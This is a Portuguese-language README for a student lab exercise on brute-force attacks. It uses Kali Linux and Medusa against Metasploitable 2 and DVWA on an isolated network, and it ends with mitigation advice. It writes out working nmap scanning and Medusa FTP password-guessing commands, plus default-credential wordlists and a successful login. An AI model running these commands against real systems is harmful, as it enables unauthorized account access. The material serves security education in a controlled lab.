# Laboratório de Ataques de Força Bruta com Kali Linux e Medusa

## Sobre o projeto

Este projeto foi desenvolvido como parte de um desafio prático da [Digital Innovation One (DIO)](https://www.dio.me/), com o objetivo de estudar técnicas de ataques de força bruta e compreender a importância das medidas de proteção contra tentativas de acesso não autorizado.

Os experimentos foram realizados em um ambiente virtualizado e controlado, utilizando Kali Linux, Metasploitable 2 e DVWA, com o auxílio de ferramentas de segurança, especialmente o Medusa.

## Objetivos

- Compreender o funcionamento dos ataques de força bruta.
- Conhecer e utilizar a ferramenta Medusa.
- Realizar testes controlados em serviços FTP, SMB e aplicações web.
- Compreender o processo de enumeração de usuários.
- Identificar vulnerabilidades relacionadas à autenticação.
- Conhecer medidas de prevenção contra ataques de tentativa de senhas.

## Ambiente utilizado

| Componente | Descrição |
|---|---|
| VirtualBox | Software de virtualização |
| Kali Linux | Sistema operacional utilizado nos testes |
| Metasploitable 2 | Máquina virtual vulnerável para laboratório |
| DVWA | Aplicação web intencionalmente vulnerável |
| Medusa | Ferramenta para testes de autenticação |
| Nmap | Ferramenta para descoberta de hosts e serviços |

### Topologia do laboratório

O ambiente foi configurado com máquinas virtuais no VirtualBox, utilizando uma rede isolada para a realização dos experimentos.

- Máquina atacante: Kali Linux.
- Máquina alvo: Metasploitable 2.
- Aplicação web vulnerável: DVWA.

## Conceitos estudados

### 1. Ataque de força bruta (Brute Force)

É uma técnica utilizada para tentar descobrir credenciais por meio de diversas combinações de senhas até encontrar uma combinação válida.

Esse tipo de ataque pode explorar senhas fracas, previsíveis ou reutilizadas.

### 2. Password Spraying

Consiste em testar uma ou poucas senhas comuns contra diferentes contas de usuários, em vez de testar muitas senhas em uma única conta.

Essa técnica busca evitar mecanismos de bloqueio que monitoram repetidas tentativas contra um único usuário.

### 3. Wordlists

São listas de palavras ou senhas utilizadas em testes de autenticação. Podem conter senhas comuns, combinações simples e outras possibilidades utilizadas para avaliar a resistência das credenciais.

### 4. Medusa

O Medusa é uma ferramenta de código aberto utilizada para testes de autenticação em diferentes serviços de rede. Permite automatizar tentativas de autenticação e avaliar a resistência de credenciais em ambientes controlados.

## Experimentos realizados

### 1. Alcançando a máquina vulnerável – Metasploitable 2

Nesta etapa, foi realizado o reconhecimento inicial da máquina Metasploitable 2, utilizando o Kali Linux como máquina de análise.

**Identificação dos serviços com Nmap**

Foi utilizado o Nmap para verificar portas específicas e identificar as versões dos serviços em execução.

**Comando utilizado:**

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

Portas verificadas:

| Porta | Serviço |
|---|---|
| 21 | FTP |
| 22 | SSH |
| 80 | HTTP |
| 139 | NetBIOS/SMB |
| 445 | SMB |

**Teste de conexão FTP**

Após o reconhecimento inicial, foi realizada uma tentativa de conexão com o serviço FTP.

```bash
ftp 192.168.56.101
```

O objetivo foi verificar a disponibilidade do serviço e estabelecer uma conexão com a máquina alvo.

**Evidências:**

- `images/01-nmap-servicos.png`
- `images/02-conexao-ftp.png`

### 2. Criando arquivos de usuários e senhas comuns

Nesta etapa, foram criados dois arquivos de texto contendo usuários e senhas comuns, que seriam utilizados pelo Medusa durante o teste de força bruta no serviço FTP.

**Criação do arquivo de usuários:**

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

O arquivo `users.txt` contém os seguintes usuários:

```text
user
msfadmin
admin
root
```

**Criação do arquivo de senhas:**

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

O arquivo `pass.txt` contém as seguintes senhas:

```text
123456
password
qwerty
msfadmin
```

### 3. Executando o ataque de força bruta com Medusa

Com os arquivos de usuários e senhas preparados, foi utilizado o Medusa para realizar tentativas automatizadas de autenticação no serviço FTP da máquina Metasploitable 2.

**Comando utilizado:**

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

Descrição dos parâmetros:

| Parâmetro | Função |
|---|---|
| `-h` | Define o endereço IP da máquina alvo |
| `-U` | Especifica o arquivo com a lista de usuários |
| `-P` | Especifica o arquivo com a lista de senhas |
| `-M ftp` | Define o módulo FTP |
| `-t 6` | Define até 6 processos/threads de execução |

**Validação da autenticação**

Após a execução do Medusa, foi realizada uma conexão manual com o serviço FTP para verificar o acesso.

```bash
ftp 192.168.56.101
```

**Resultado obtido:**

```text
Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name: msfadmin
331 Please specify the password.
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```

O retorno `230 Login successful` confirmou que a autenticação foi realizada com sucesso utilizando o usuário `msfadmin`.

**Conclusão do experimento:**

O teste demonstrou que a utilização de credenciais fracas e previsíveis pode permitir o acesso não autorizado a serviços de rede. A automação das tentativas por meio do Medusa facilitou a identificação de uma combinação válida de autenticação.

**Evidências:**

- `images/03-wordlists.png`
- `images/04-medusa-ftp.png`
- `images/05-validacao-ftp.png`

### 4. Teste de autenticação no DVWA

**Objetivo:** compreender como aplicações web podem ser vulneráveis a tentativas automatizadas de autenticação.

**Ambiente:** Kali Linux e DVWA.

**Procedimento:**

1. Acesso à aplicação DVWA.
2. Configuração do nível de segurança utilizado no laboratório.
3. Identificação do formulário de autenticação.
4. Preparação das credenciais de teste.
5. Execução das tentativas automatizadas.
6. Análise dos resultados obtidos.

**Ferramenta e comando utilizados:**

```bash
# A preencher conforme os procedimentos da aula.
```

**Resultado observado:**

A preencher após a documentação do experimento.

### 5. Password Spraying em SMB

**Objetivo:** compreender como o password spraying pode ser utilizado para testar a resistência das credenciais de diferentes usuários em um serviço SMB.

**Ambiente:** Kali Linux e Metasploitable 2.

**Procedimento:**

1. Identificação do serviço SMB na máquina alvo.
2. Enumeração dos usuários disponíveis.
3. Preparação de uma lista de usuários e senhas de teste.
4. Execução das tentativas controladas de autenticação.
5. Análise dos resultados.

**Comandos utilizados:**

```bash
# A preencher conforme os procedimentos da aula.
```

**Resultado observado:**

A preencher após a documentação do experimento.

## Medidas de prevenção e mitigação

Os experimentos demonstram a importância de implementar mecanismos de proteção contra tentativas indevidas de autenticação.

Entre as principais medidas estão:

- Utilizar senhas fortes e exclusivas.
- Implementar autenticação multifator (MFA).
- Limitar a quantidade de tentativas de autenticação.
- Aplicar bloqueios temporários após sucessivas tentativas inválidas.
- Monitorar logs de autenticação e atividades suspeitas.
- Desabilitar serviços desnecessários.
- Restringir o acesso aos serviços por meio de regras de firewall.
- Evitar a utilização de contas e senhas padrão.
- Implementar políticas de segurança e atualização dos sistemas.

## Conclusão

A realização deste laboratório permitiu compreender, na prática, como funcionam os ataques de força bruta e password spraying, além de conhecer ferramentas utilizadas em auditorias de segurança, como o Medusa.

Os testes envolvendo FTP, aplicações web e SMB demonstraram a importância da proteção dos mecanismos de autenticação e da utilização de boas práticas de segurança.

O desafio também proporcionou contato prático com ambientes virtualizados, ferramentas de análise e técnicas utilizadas em testes de segurança da informação.



